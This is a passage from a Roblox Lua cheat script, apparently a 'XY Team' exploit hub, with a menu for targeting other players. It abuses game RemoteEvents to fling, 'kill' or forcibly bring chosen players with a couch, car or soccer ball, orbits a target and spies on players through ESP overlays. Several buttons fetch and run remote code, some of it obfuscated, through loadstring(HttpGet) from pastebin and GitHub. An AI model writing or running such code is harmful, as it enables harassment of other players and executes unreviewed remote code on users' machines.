      pcall(function() instance3.Parent = v38 end)
      return true
    end

    return false
  end

  function f6()
    if v40 then
      return
    end

    task.wait(0.3)
    local setColor

    local function f26()
      setColor = localPlayer7.PlayerGui.ToolGui.ToolSettings.Settings.PropsColor.SetColor
    end

    if not pcall(f26) or not setColor then
      f5("XY Team", "Internet Problems!", 5, "rbxassetid://130069738634749")
      f14()
      return
    end

    v40 = true
    task.spawn(function()
      local v104 = 0

      while v40 do
        local color2 = Color3.fromHSV(v104 / 360, 1, 1)

        if not (pcall(function() setColor:FireServer(color2) end)
          or pcall(function() setColor:FireServer(Vector3.new(color2.R, color2.G, color2.B)) end)) then
          pcall(function() setColor:FireServer({ color2.R, color2.G, color2.B }) end)
        end

        v104 = (v104 + 1) % 360
        task.wait(0.02)
      end
    end)
  end

  function f14()
    if instance3 and instance3.Parent == v38 then
      pcall(function() instance3.Parent = v39 end)
    end

    instance3 = nil
  end

  function f7()
    v40 = false
    f14()
  end

  localPlayer7.CharacterAdded:Connect(function(p23)
    v38 = p23
    v39 = localPlayer7.Backpack

    if key2 then
      if not f13(key2) then
        f5(
          "XY Team", "You don't have " .. key2 .. " – requesting it...", 5,
          "rbxassetid://130069738634749"
        )

        if toggles[key2] then
          toggles[key2]:Set(false)
        end

        key2 = nil
      else
        f6()
      end
    end
  end)
  v41 = {}

  local function f27(key3)
    v41[key3] = Tab:AddToggle({
      Name = "RGB " .. key3,
      Default = false,
      Callback = function(value112)
        if value112 then
          if key2 and key2 ~= key3 then
            v41[key2]:Set(false)
          end

          if not f13(key3) then
            f5(
              "XY Team", "You don't have " .. key3 .. " – requesting it...", 5,
              "rbxassetid://130069738634749"
            )
            v41[key3]:Set(false)
            return
          end

          key2 = key3
          f6()
        elseif key2 == key3 then
          f7()
          key2 = nil
        end
      end,
    })
  end

  for _, value113 in ipairs({
    "Boombox", "Megaphone", "BrushAndPalette", "Cupcake", "Lipstick", "MuffinBlueBerry",
    "PaintRoller", "PowderCompactBrush", "SprayCan", "CakePink", "Bow", "Donut", "HorseBrush",
    "FoamFinger", "GlowingBatons",
  }) do
    f27(value113)
  end

  Tab = window:MakeTab({
    Name = "「 People 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 Orbit Function 」" })

  list3 = {}
  listAddDropdown = nil

  local function getPlayers2()
    list3 = {}

    for _, value114 in pairs(players:GetPlayers()) do
      table.insert(list3, value114.Name)
    end

    if listAddDropdown then
      listAddDropdown:Refresh(list3, true)
    end
  end

  players.PlayerAdded:Connect(getPlayers2)
  players.PlayerRemoving:Connect(getPlayers2)

  getPlayers2()
  value18 = nil
  v42 = 5
  v43 = 2
  value19 = false
  listAddDropdown = Tab:AddDropdown({
    Name = "「 List 」",
    Default = list3[1] or "Brak graczy",
    Options = list3,
    Callback = function(value115)
      value18 = value115
      print(".", value115)
    end,
  })
  SliderDistance = Tab:AddSlider({
    Name = "「 Orbit Radius 」",
    Min = 0,
    Max = 50,
    Default = 5,
    Color = Color3.fromRGB(255, 255, 255),
    Increment = 1,
    ValueName = "studs",
    Callback = function(value116)
      v42 = value116
      print(".", value116, "studs")
    end,
  })
  SliderSpeed = Tab:AddSlider({
    Name = "「 Orbit Speed 」",
    Min = 0,
    Max = 10,
    Default = 2,
    Color = Color3.fromRGB(255, 255, 255),
    Increment = 0.1,
    ValueName = "speed",
    Callback = function(value117)
      v43 = value117
      print(".", value117, "speed")
    end,
  })

  function findFirstChild3()
    local localPlayer34 = players.LocalPlayer
    local v105 = localPlayer34.Character or localPlayer34.CharacterAdded:Wait()
    local humanoidRootPart11 = v105:FindFirstChild("HumanoidRootPart")

    if not humanoidRootPart11 then
      return
    end

    fireServer3()
    local findFirstChild33

    for i11 = 1, 10 do
      findFirstChild33 = workspaceService.Vehicles:FindFirstChild(localPlayer34.Name .. "Car")

      if findFirstChild33 then
        break
      end

      task.wait(0.5)
    end

    if not findFirstChild33 then
      return
    end

    local seats = findFirstChild33:FindFirstChild("Seats")

    local vehicleSeat2 = seats
    vehicleSeat2 = seats and findFirstChild33.Seats:FindFirstChild("VehicleSeat")

    local sit

    if vehicleSeat2 and v105:FindFirstChildOfClass("Humanoid") and not v105.Humanoid.Sit then
      repeat
        humanoidRootPart11.CFrame = vehicleSeat2.CFrame * CFrame.new(0, 2, 0)
        task.wait()
        sit = v105.Humanoid.Sit or not findFirstChild33.Parent
      until sit
    end

    while value19 and v105.Humanoid.Sit do
      local findFirstChild34 = players:FindFirstChild(value18)

      if findFirstChild34 and findFirstChild34.Character then
        local head = findFirstChild34.Character:FindFirstChild("Head")

        if head then
          local position = head.Position
          local v106 = tick() * v43
          local v107 = position + Vector3.new(math.cos(v106) * v42, 0, math.sin(v106) * v42)

          if findFirstChild33.PrimaryPart then
            findFirstChild33:SetPrimaryPartCFrame(CFrame.new(v107, position))
          end
        end
      end

      task.wait(0.03)
    end
  end

  function fireServer3()
    args = { "DeleteAllVehicles" }
    replicatedStorage.RE:FindFirstChild("1Ca1r"):FireServer(unpack(args))
    local localPlayer35 = players.LocalPlayer
    local humanoidRootPart12 = (localPlayer35.Character
      or localPlayer35.CharacterAdded:Wait()):FindFirstChild("HumanoidRootPart")

    if not humanoidRootPart12 then
      return
    end

    humanoidRootPart12.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
    task.wait(0.5)
    local re = replicatedStorage:FindFirstChild("RE")

    if re and re:FindFirstChild("1Ca1r") then
      re["1Ca1r"]:FireServer("PickingCar", "SchoolBus")
    end

    task.wait(1)
  end

  toggle = Tab:AddToggle({
    Name = "「 Orbiting 」",
    Default = false,
    Callback = function(value118)
      value19 = value118

      if value19 then
        findFirstChild3()
      end
    end,
  })
  Tab:AddSection({ Name = "「 Couch Function 」" })
  localPlayer8 = players.LocalPlayer
  currentCamera = workspace.CurrentCamera
  getgenv().Target = nil
  value20 = nil
  live = {}
  local addDropdown = Tab:AddDropdown({
    Name = "「 Select the player you want to Kill/Bring 」",
    Options = getgenv().SharedPlayersList,
    Default = "",
    Callback = function(value119)
      getgenv().Target = value119
      value20 = value119
      getgenv().SharedChasingPlayer = value119
    end,
  })
  local registerDropdown = RegisterDropdown

  function findFirstChild4()
    local v108 = localPlayer8.Character

    if v108 then
      local chaosCouch = v108:FindFirstChild("Chaos.Couch")
        or localPlayer8.Backpack:FindFirstChild("Chaos.Couch")

      if chaosCouch then
        chaosCouch:Destroy()
      end
    end

    replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s")
      :FireServer("ClearAllTools")
  end

  registerDropdown(addDropdown)

  function findFirstChild11()
    local findFirstChild35 = players:FindFirstChild(getgenv().Target)

    if not findFirstChild35 then
      return
    end

    if not findFirstChild35.Character
      or not findFirstChild35.Character:FindFirstChild("HumanoidRootPart") then
      return
    end

    local v109 = localPlayer8.Character
    local humanoid12 = v109 and v109:FindFirstChildOfClass("Humanoid")
    local humanoidRootPart13 = v109 and v109:FindFirstChild("HumanoidRootPart")
    local humanoidRootPart14 = findFirstChild35.Character.HumanoidRootPart

    if not (humanoid12 and humanoidRootPart13 and humanoidRootPart14) then
      return
    end

    local position2 = humanoidRootPart14.Position
    local cframe12 = humanoidRootPart14.CFrame

    live[findFirstChild35.Name] = { Position = position2, CFrame = cframe12 }
    local position3 = humanoidRootPart13.Position
    replicatedStorage.RE["1Clea1rTool1s"]:FireServer("ClearAllTools")
    task.wait(0.2)
    replicatedStorage.RE["1Too1l"]:InvokeServer("PickingTools", "Couch")
    task.wait(0.3)
    local couch = localPlayer8.Backpack:FindFirstChild("Couch")

    if couch then
      couch.Parent = v109
    end

    task.wait(0.1)
    virtualInputManager:SendKeyEvent(true, Enum.KeyCode.F, false, game)
    task.wait(0.1)
    humanoid12:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
    currentCamera.CameraSubject = findFirstChild35.Character:FindFirstChild("Head")
      or humanoidRootPart14 or humanoid12

    local bringPosition = Instance.new("BodyPosition")
    bringPosition.Name = "BringPosition"
    bringPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
    bringPosition.D = 10
    bringPosition.P = 30000
    bringPosition.Position = humanoidRootPart13.Position
    bringPosition.Parent = humanoidRootPart14

    task.spawn(function()
      local v110 = tick()
      local total = 0

      while tick() - v110 < 5 do
        local humanoid13 = findFirstChild35.Character:FindFirstChildOfClass("Humanoid")

        if not (humanoid13 and not humanoid13.Sit) then
          break
        end

        local position4 = humanoidRootPart14.Position
        local velocity = humanoidRootPart14.Velocity

        total = total + 50
        humanoidRootPart13.CFrame = CFrame.new(
          position4 + velocity / 1.5 + Vector3.new(0, 2, 0)
        ) * CFrame.Angles(math.rad(total), 0, 0)
        bringPosition.Position = humanoidRootPart13.Position + Vector3.new(2, 0, 0)
        task.wait()
      end

      bringPosition:Destroy()
      humanoid12:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
      currentCamera.CameraSubject = humanoid12

      for _, value120 in pairs(v109:GetDescendants()) do
        if value120:IsA("BasePart") then
          local zero = Vector3.zero
          local zero2 = Vector3.zero

          value120.Velocity = zero
          value120.RotVelocity = zero2
        end
      end

      local v111 = live[findFirstChild35.Name]

      if v111 and findFirstChild35.Character
        and findFirstChild35.Character:FindFirstChild("HumanoidRootPart") then
        findFirstChild35.Character.HumanoidRootPart.CFrame = v111.CFrame
        live[findFirstChild35.Name] = nil
      end

      humanoidRootPart13.CFrame = CFrame.new(position3)
      task.wait(0.3)
      local couch2 = v109:FindFirstChild("Couch")

      if couch2 then
        couch2.Parent = localPlayer8.Backpack
      end

      task.wait(0.01)
      replicatedStorage.RE["1Too1l"]:InvokeServer("PickingTools", "Couch")
      task.wait(0.2)
    end)
  end

  local function connect9(p24)
    p24:WaitForChild("Humanoid").Died:Connect(findFirstChild4)
    findFirstChild4()
  end

  if localPlayer8.Character then
    connect9(localPlayer8.Character)
  end

  localPlayer8.CharacterAdded:Connect(connect9)

  Tab:AddButton({
    Name = "Bring By Couch",
    Callback = function()
      if not getgenv().Target then
        return
      end

      findFirstChild11()
    end,
  })
  Tab:AddButton({
    Name = "Kill By Couch",
    Callback = function()
      if not value20 then
        return
      end

      local findFirstChild36 = players:FindFirstChild(value20)

      if not (findFirstChild36 and findFirstChild36.Character
        and findFirstChild36.Character:FindFirstChild("HumanoidRootPart")) then
        return
      end

      local v112 = localPlayer8.Character
      local humanoid14 = v112 and v112:FindFirstChildOfClass("Humanoid")
      local humanoidRootPart15 = v112 and v112:FindFirstChild("HumanoidRootPart")
      local humanoidRootPart16 = findFirstChild36.Character.HumanoidRootPart

      if not (humanoid14 and humanoidRootPart15 and humanoidRootPart16) then
        return
      end

      local position5 = humanoidRootPart15.Position
      local vector = Vector3.new(145.51, -350.09, 21.58)

      replicatedStorage.RE["1Clea1rTool1s"]:FireServer("ClearAllTools")
      task.wait(0.2)
      replicatedStorage.RE["1Too1l"]:InvokeServer("PickingTools", "Couch")
      task.wait(0.3)
      local couch3 = localPlayer8.Backpack:FindFirstChild("Couch")

      if couch3 then
        couch3.Parent = v112
      end

      task.wait(0.1)
      virtualInputManager:SendKeyEvent(true, Enum.KeyCode.F, false, game)
      task.wait(0.1)
      humanoid14:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
      currentCamera.CameraSubject = findFirstChild36.Character:FindFirstChild("Head")
        or humanoidRootPart16 or humanoid14

      local bringPosition2 = Instance.new("BodyPosition")
      bringPosition2.Name = "BringPosition"
      bringPosition2.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
      bringPosition2.D = 10
      bringPosition2.P = 30000
      bringPosition2.Position = humanoidRootPart15.Position
      bringPosition2.Parent = humanoidRootPart16

      task.spawn(function()
        local v113 = tick()
        local total2 = 0

        while tick() - v113 < 5 do
          local humanoid15 = findFirstChild36.Character:FindFirstChildOfClass("Humanoid")

          if not (humanoid15 and not humanoid15.Sit) then
            break
          end

          local position6 = humanoidRootPart16.Position
          local velocity2 = humanoidRootPart16.Velocity

          total2 = total2 + 50
          humanoidRootPart15.CFrame = CFrame.new(
            position6 + velocity2 / 1.5 + Vector3.new(0, 2, 0)
          ) * CFrame.Angles(math.rad(total2), 0, 0)
          bringPosition2.Position = humanoidRootPart15.Position + Vector3.new(2, 0, 0)
          task.wait()
        end

        bringPosition2:Destroy()
        humanoid14:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
        currentCamera.CameraSubject = humanoid14

        for _, value121 in pairs(v112:GetDescendants()) do
          if value121:IsA("BasePart") then
            local zero3 = Vector3.zero
            local zero4 = Vector3.zero

            value121.Velocity = zero3
            value121.RotVelocity = zero4
          end
        end

        humanoidRootPart15.CFrame = CFrame.new(vector)
        task.wait(0.3)
        local couch4 = v112:FindFirstChild("Couch")

        if couch4 then
          couch4.Parent = localPlayer8.Backpack
        end

        task.wait(0.01)
        replicatedStorage.RE["1Too1l"]:InvokeServer("PickingTools", "Couch")
        task.wait(0.2)
        humanoidRootPart15.CFrame = CFrame.new(position5)
      end)
    end,
  })
  Tab:AddSection({ Name = "「 Kill Function 」" })

  RegisterDropdown((Tab:AddDropdown({
    Name = "Select Person",
    Default = "",
    Options = getgenv().SharedPlayersList,
    Callback = function(value122)
      getgenv().Target = value122
      getgenv().SharedChasingPlayer = value122
    end,
  })))

  Tab:AddButton({
    Name = "Kill By Car",
    Callback = function()
      args = { "DeleteAllVehicles" }
      replicatedStorage.RE:FindFirstChild("1Ca1r"):FireServer(unpack(args))
      local v114 = getgenv().Target
      local localPlayer36 = players.LocalPlayer
      local v115 = localPlayer36.Character
      local humanoid16 = v115:FindFirstChildOfClass("Humanoid")
      local humanoidRootPart17 = v115:FindFirstChild("HumanoidRootPart")
      local vehicles3 = workspaceService:FindFirstChild("Vehicles")
      local cframe13 = humanoidRootPart17.CFrame

      if not v114 or not humanoid16 then
        return
      end

      local findFirstChild37 = vehicles3:FindFirstChild(localPlayer36.Name .. "Car")

      if not findFirstChild37 then
        if humanoidRootPart17 and v114 then
          humanoidRootPart17.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
          task.wait(0.5)
          replicatedStorage.RE:FindFirstChild("1Ca1r"):FireServer(
            "PickingCar", "CopUnderCoverSUV"
          )
          task.wait(0.5)
          findFirstChild37 = vehicles3:FindFirstChild(localPlayer36.Name .. "Car")
          task.wait(0.5)
          local seats2 = findFirstChild37:FindFirstChild("Seats")

          local vehicleSeat3 = seats2
          vehicleSeat3 = seats2 and findFirstChild37.Seats:FindFirstChild("VehicleSeat")

          if vehicleSeat3 then
            repeat
              task.wait()
              humanoidRootPart17.CFrame = vehicleSeat3.CFrame
                * CFrame.new(0, math.random(-1, 1), 0)
            until humanoid16.Sit
          end
        end
      end

      task.wait(0.5)
      findFirstChild37 = vehicles3:FindFirstChild(localPlayer36.Name .. "Car")

      if findFirstChild37 and not humanoid16.Sit then
        local seats3 = findFirstChild37:FindFirstChild("Seats")

        local vehicleSeat4 = seats3
        vehicleSeat4 = seats3 and findFirstChild37.Body:FindFirstChild("VehicleSeat")

        if vehicleSeat4 then
          repeat
            task.wait()
            humanoidRootPart17.CFrame = vehicleSeat4.CFrame
              * CFrame.new(0, math.random(-1, 1), 0)
          until humanoid16.Sit
        end
      end

      local findFirstChild38 = players:FindFirstChild(getgenv().Target)

      if findFirstChild38 then
        local v116 = findFirstChild38.Character
        local humanoid17 = v116:FindFirstChildOfClass("Humanoid")
        local humanoidRootPart18 = v116:FindFirstChild("HumanoidRootPart")

        if v116 and humanoid17 and humanoidRootPart18 then
          if not humanoid17.Sit then
            while not humanoid17.Sit do
              task.wait()

              local function f28(humanoidRootPart19, p25, cframe14)
                findFirstChild37:SetPrimaryPartCFrame(CFrame.new(humanoidRootPart19.Position)
                  * p25 * cframe14)
              end

              f28(
                humanoidRootPart18,
                CFrame.new(0, 1, 0)
                  + humanoid17.MoveDirection * humanoidRootPart18.Velocity.Magnitude / 1.05,
                CFrame.Angles(math.rad(0), 0, 0)
              )
              f28(
                humanoidRootPart18,
                CFrame.new(0, -2.25, 5)
                  + humanoid17.MoveDirection * humanoidRootPart18.Velocity.Magnitude / 1.05,
                CFrame.Angles(math.rad(0), 0, 0)
              )
              f28(
                humanoidRootPart18,
                CFrame.new(0, 2.25, 0.25)
                  + humanoid17.MoveDirection * humanoidRootPart18.Velocity.Magnitude / 1.1,
                CFrame.Angles(math.rad(95), 0, 0)
              )
              f28(
                humanoidRootPart18,
                CFrame.new(-2.25, -1.5, 2.25)
                  + humanoid17.MoveDirection * humanoidRootPart18.Velocity.Magnitude / 1.1,
                CFrame.Angles(math.rad(45), 0, 0)
              )
              f28(
                humanoidRootPart18,
                CFrame.new(0, 1.5, 0)
                  + humanoid17.MoveDirection * humanoidRootPart18.Velocity.Magnitude / 1.05,
                CFrame.Angles(math.rad(0), 0, 0)
              )
              f28(
                humanoidRootPart18,
                CFrame.new(0, -1.5, 0)
                  + humanoid17.MoveDirection * humanoidRootPart18.Velocity.Magnitude / 1.05,
                CFrame.Angles(math.rad(0), 0, 0)
              )
            end

            task.wait(0.1)
            findFirstChild37:SetPrimaryPartCFrame(CFrame.new(0, -470, 0))
            task.wait(0.2)
            humanoid16.Sit = false
            task.wait(0.1)
            humanoidRootPart17.CFrame = cframe13
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Fling Section 」" })
  Tab:AddButton({
    Name = "Fling All By Ball",
    Callback = function()
      local localPlayer37 = players.LocalPlayer
      local text5 = "WorkspaceCom/001_SoccerBalls/Soccer" .. localPlayer37.Name

      getgenv().Target = nil
      local flag5 = false

      local function fireServer5()
        argsClear = { "PlayerWantsToDeleteTool", "SoccerBall" }
        replicatedStorage.RE:FindFirstChild("1Clea1rTool1s"):FireServer(unpack(argsClear))
        argsTool = { "PickingTools", "SoccerBall" }
        replicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack(argsTool))
        localPlayer37.Backpack:FindFirstChild("SoccerBall")
        local v117, v118, v119

        repeat
          task.wait()
          v117 = localPlayer37.Backpack
          v119 = v14
          v118 = 3564673762939
        until v117:FindFirstChild(v119[v118])

        local soccerBall = localPlayer37.Backpack:FindFirstChild("SoccerBall")

        if not soccerBall then
          return
        end

        soccerBall.Parent = localPlayer37.Character
        task.wait(0.25)
      end

      local function getChildren9(instance8)
        for _, value123 in ipairs(instance8:GetChildren()) do
          if value123:IsA("BodyForce") or value123:IsA("BodyVelocity")
            or value123:IsA("BodyAngularVelocity") then
            value123:Destroy()
          end
        end
      end

      local function makeNoCollisionConstraint(p26, p27)
        for _, value124 in ipairs(p27:GetDescendants()) do
          if value124:IsA("BasePart") then
            local noCollisionConstraint = Instance.new("NoCollisionConstraint")
            noCollisionConstraint.Part0 = p26
            noCollisionConstraint.Part1 = value124
            noCollisionConstraint.Parent = p26
          end
        end
      end

      local function makeBodyForce(parent)
        getChildren9(parent)

        local bodyForce = Instance.new("BodyForce")
        bodyForce.Force = Vector3.new(900000000, 900000000, 900000000)
        bodyForce.Parent = parent

        local bodyVelocity = Instance.new("BodyVelocity")
        bodyVelocity.Velocity = Vector3.new(900000000, 900000000, 900000000)
        bodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
        bodyVelocity.P = 10000000
        bodyVelocity.Parent = parent
      end

      local connect10

      local function findFirstChild39(p28)
        local v120 = p28.Character or p28.CharacterAdded:Wait()
        local humanoidRootPart20 = v120:FindFirstChild("HumanoidRootPart")

        if not humanoidRootPart20 then
          return
        end

        local ok, result = pcall(function()
          local v121 = workspace

          for _, value125 in ipairs(text5:split("/")) do
            v121 = v121:WaitForChild(value125, 5)
          end

          return v121
        end)

        if not ok or not result then
          return
        end

        result.Anchored = false
        result.CanCollide = true
        result.Massless = false

        getChildren9(result)
        makeNoCollisionConstraint(result, v120)
        makeBodyForce(result)
        f2(connect10)
        local position7 = humanoidRootPart20.Position
        local flag6 = true

        connect10 = runService.Heartbeat:Connect(function()
          if not result or not humanoidRootPart20 or not humanoidRootPart20.Parent then
            f2(connect10)
            connect10 = nil
            return
          end

          local position8 = humanoidRootPart20.Position
          local magnitude = (position8 - position7).Magnitude

          position7 = position8
          local v122 = humanoidRootPart20.Position + Vector3.new(0, -0.5, 0)

          if magnitude > 1 then
            local lookVector = humanoidRootPart20.CFrame.LookVector
            result.CFrame = CFrame.new(v122 + lookVector * 10)
          else
            local v123 = flag6
            result.CFrame = CFrame.new(v122 + Vector3.new(0, v123 and 3 or -3, 0))
            flag6 = not flag6
          end
        end)
      end

      local function findFirstChild40(p29)
        local humanoidRootPart21 = p29.Character
          and p29.Character:FindFirstChild("HumanoidRootPart")
        return humanoidRootPart21 and math.abs(humanoidRootPart21.Velocity.Y) > 100
      end

      local function fireServer6()
        flag5 = true
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "Script started flinging players.",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
        fireServer5()
        local v124 = { CFrame.new(0, 0, 0) }
        players.LocalPlayer.Character:WaitForChild("SoccerBall")
          :WaitForChild("FootballInteraction"):FireServer(unpack(v124))

        for _, value126 in ipairs((players:GetPlayers())) do
          if value126 ~= localPlayer37 then
            getgenv().Target = value126.Name
            findFirstChild39(value126)
            local total3 = 0

            while total3 < 3 and value126.Character
              and value126.Character:FindFirstChild("Humanoid") do
              if findFirstChild40(value126) then
                break
              end

              task.wait(0.2)
              total3 = total3 + 0.2
            end
          end
        end

        flag5 = false
        f2(connect10)
        connect10 = nil
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "Every player got flinged!.",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
      end

      if not flag5 then
        fireServer6()
      end
    end,
  })
  Tab:AddSection({ Name = "「 View 」" })

  v44 = false
  v45 = nil
  connect3 = nil

  function f15(p30)
    if p30 and typeof(p30) == "RBXScriptConnection" then
      p30:Disconnect()
    end
  end

  function toggleView(p31)
    v44 = p31

    if p31 then
      if v45 then
        local v125 = v45

        if v125 then
          workspaceService.CurrentCamera.CameraSubject = v125.Character
          f15(connect3)
          connect3 = v125.CharacterAdded:Connect(function(p32)
            workspaceService.CurrentCamera.CameraSubject = p32
          end)
          sanderXYdeluxui:MakeNotification({
            Name = "View",
            Content = "You're watching: " .. v125.Name,
            Image = "rbxassetid://4483345998",
            Time = 6,
          })
        else
          print(".")
          v44 = false
        end
      else
        print(".")
        v44 = false
      end
    else
      f15(connect3)
      connect3 = nil
      local localPlayer38 = players.LocalPlayer

      if localPlayer38 and localPlayer38.Character then
        workspaceService.CurrentCamera.CameraSubject = localPlayer38.Character
      end
    end
  end

  function findPlayerByPartialNameOrNickname(text6)
    local lower = text6:sub(1, 2):lower()

    for _, value127 in ipairs(players:GetPlayers()) do
      if value127.Name:lower():sub(1, 2) == lower
        or value127.DisplayName and value127.DisplayName:lower():sub(1, 2) == lower then
        return value127
      end
    end

    return nil
  end

  Tab:AddTextbox({
    Name = "Player Name :",
    Default = "",
    TextDisappear = true,
    Callback = function(value128)
      v45 = findPlayerByPartialNameOrNickname(value128)

      if v45 then
        print("." .. v45.Name)

        if v44 then
          toggleView(false)
          toggleView(true)
        end
      else
        print(".")

        if v44 then
          toggleView(false)
        end
      end
    end,
  })
  Tab:AddToggle({
    Name = "View",
    Default = false,
    Callback = function(value129)
      v44 = value129
      toggleView(value129)
    end,
  })
  Tab:AddSection({ Name = "「 Goto 」" })

  value21 = nil
  RegisterDropdown((Tab:AddDropdown({
    Name = "Choose who you want to Goto",
    Description = nil,
    Options = getgenv().SharedPlayersList,
    Callback = function(value130)
      value21 = value130
      getgenv().SharedChasingPlayer = value130
    end,
  })))
  Tab:AddButton({
    Name = "Goto",
    Description = nil,
    Callback = function()
      if value21 then
        local findFirstChild41 = players:FindFirstChild(value21)

        if findFirstChild41 and findFirstChild41.Character
          and findFirstChild41.Character:FindFirstChild("HumanoidRootPart") then
          players.LocalPlayer.Character.HumanoidRootPart.CFrame = findFirstChild41
            .Character.HumanoidRootPart.CFrame
        end
      end
    end,
  })
  players.PlayerRemoving:Connect(function(p33)
    if v45 == p33 then
      v45 = nil

      if v44 then
        toggleView(false)
        sanderXYdeluxui:MakeNotification({
          Name = "Sander X",
          Content = p33.Name .. " has left",
          Image = "rbxassetid://4483345998",
          Time = 5,
        })
      end
    end
  end)

  function maintainView()
    while wait() do
      if v44 and v45 then
        local v126 = v45

        if v126 and workspaceService.CurrentCamera.CameraSubject ~= v126.Character then
          workspaceService.CurrentCamera.CameraSubject = v126.Character
        end
      end
    end
  end

  spawn(maintainView)

  Tab:AddSection({ Name = "「 Effects Add-ons 」" })
  Tab:AddTextbox({
    Name = "Gravity",
    Description = "",
    Default = tostring(workspace.Gravity),
    Callback = function(value131)
      local gravity = tonumber(value131)

      if gravity then
        workspace.Gravity = gravity
        print("?", ".")
      else
        print(".")
      end
    end,
  })

  value22 = false

  function f16()
    userInputService.JumpRequest:connect(function()
      if value22 then
        players.LocalPlayer.Character:FindFirstChildOfClass("Humanoid"):ChangeState("Jumping")
      end
    end)
  end

  Tab:AddToggle({
    Name = "Infinite Jump",
    Default = false,
    Callback = function(value132)
      value22 = value132

      if value22 then
        f16()
      end
    end,
  })
  Tab:AddButton({
    Name = "Click Teleport",
    Callback = function() loadstring(game:HttpGet("https://pastefy.app/Ro0n1K3w/raw"))() end,
  })
  Tab:AddButton({
    Name = "Telekinesis",
    Callback = function() loadstring(game:HttpGet("https://pastebin.com/raw/h4VWC9dc"))() end,
  })
  Tab:AddButton({
    Name = "illusion TP",
    Callback = function()
      loadstring(
        game:HttpGet("https://raw.githubusercontent.com/0Ben1/fe/main/obf_11l7Y131YqJjZ31QmV5L8pI23V02b3191sEg26E75472Wl78Vi8870jRv5txZyL1.lua.txt")
      )()
    end,
  })

  v46 = false

  function toggleIllusionV20()
    v46 = not v46

    if v46 then
      while v46 do
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = players
          .LocalPlayer.Character.HumanoidRootPart.CFrame * CFrame.new(0, 1, 0)
        tweenService:Create(
          players.LocalPlayer.Character.HumanoidRootPart, TweenInfo.new(1e-12),
          {
            CFrame = players.LocalPlayer.Character.HumanoidRootPart.CFrame
              * CFrame.new(0, -1, 0),
          }
        ):Play()
        wait(1e-12)
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = players
          .LocalPlayer.Character.HumanoidRootPart.CFrame * CFrame.Angles(
          math.rad(90), math.rad(180), math.rad(270)
        )
        tweenService:Create(
          players.LocalPlayer.Character.HumanoidRootPart,
          TweenInfo.new(0.001001001001001001),
          {
            CFrame = players.LocalPlayer.Character.HumanoidRootPart.CFrame
              * CFrame.Angles(math.rad(90), math.rad(180), math.rad(270)),
          }
        ):Play()
        wait(0.001001001001001001)
      end
    end
  end

  Tab:AddButton({
    Name = "illusion V1",
    Description = "",
    Callback = function() toggleIllusionV20() end,
  })
  Tab = window:MakeTab({
    Name = "「 ESP 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddParagraph("NOTE!", "Esp Allows you to stalk other players.")

  currentCamera2 = workspace.CurrentCamera
  localPlayer9 = players.LocalPlayer
  value23 = false
  value24 = false
  value25 = false
  list4 = {}
  list5 = {}
  list6 = {}

  function f8(size, font, color3)
    local text7 = Drawing.new("Text")
    text7.Size = size
    text7.Center = true
    text7.Outline = true
    text7.Font = font
    text7.Color = color3
    text7.Transparency = 1

    return text7
  end

  function f9(map2)
    for _, value133 in pairs(map2) do
      pcall(function() value133:Remove() end)
    end

    table.clear(map2)
  end

  map = {
    { "Head", "UpperTorso" }, { "UpperTorso", "LowerTorso" }, { "UpperTorso", "LeftUpperArm" },
    { "LeftUpperArm", "LeftLowerArm" }, { "LeftLowerArm", "LeftHand" },
    { "UpperTorso", "RightUpperArm" }, { "RightUpperArm", "RightLowerArm" },
    { "RightLowerArm", "RightHand" }, { "LowerTorso", "LeftUpperLeg" },
    { "LeftUpperLeg", "LeftLowerLeg" }, { "LeftLowerLeg", "LeftFoot" },
    { "LowerTorso", "RightUpperLeg" }, { "RightUpperLeg", "RightLowerLeg" },
    { "RightLowerLeg", "RightFoot" },
  }

  function f17()
    local line = Drawing.new("Line")
    line.Thickness = 1.5
    line.Color = Color3.fromRGB(0, 255, 0)
    line.Transparency = 1

    return line
  end

  runService.RenderStepped:Connect(function()
    f9(list4)
    f9(list5)
    f9(list6)

    for _, value134 in pairs(players:GetPlayers()) do
      if value134 ~= localPlayer9 and value134.Character then
        local v127 = value134.Character
        local humanoid18 = v127:FindFirstChildOfClass("Humanoid")
        local v128 = not humanoid18
        local head2 = v127:FindFirstChild("Head")

        if not (v128 or not head2) then
          if value23 then
            for _, value135 in pairs(map) do
              local findFirstChild42 = v127:FindFirstChild(value135[1])
              local findFirstChild43 = v127:FindFirstChild(value135[2])

              if findFirstChild42 and findFirstChild43 then
                local screenPoint, onScreen = currentCamera2:WorldToViewportPoint(
                  findFirstChild42
                  .Position
                )
                local screenPoint2, onScreen2 = currentCamera2:WorldToViewportPoint(
                  findFirstChild43
                  .Position
                )

                if onScreen and onScreen2 then
                  local v129 = f17()
                  v129.From = Vector2.new(screenPoint.X, screenPoint.Y)
                  v129.To = Vector2.new(screenPoint2.X, screenPoint2.Y)
                  v129.Visible = true

                  table.insert(list4, v129)
                end
              end
            end
          end

          if value24 and head2 then
            local screenPoint3, onScreen3 = currentCamera2:WorldToViewportPoint(head2.Position
              + Vector3.new(0, 2.7, 0))

            if onScreen3 then
              local textLabel = f8(14, 3, Color3.fromRGB(0, 255, 255))
              textLabel.Text = value134.Name
              textLabel.Position = Vector2.new(
                screenPoint3.X - textLabel.TextBounds.X / 2, screenPoint3.Y
              )
              textLabel.Visible = true

              table.insert(list5, textLabel)
            end
          end

          if value25 and humanoid18 and humanoid18.Health > 0 and head2 then
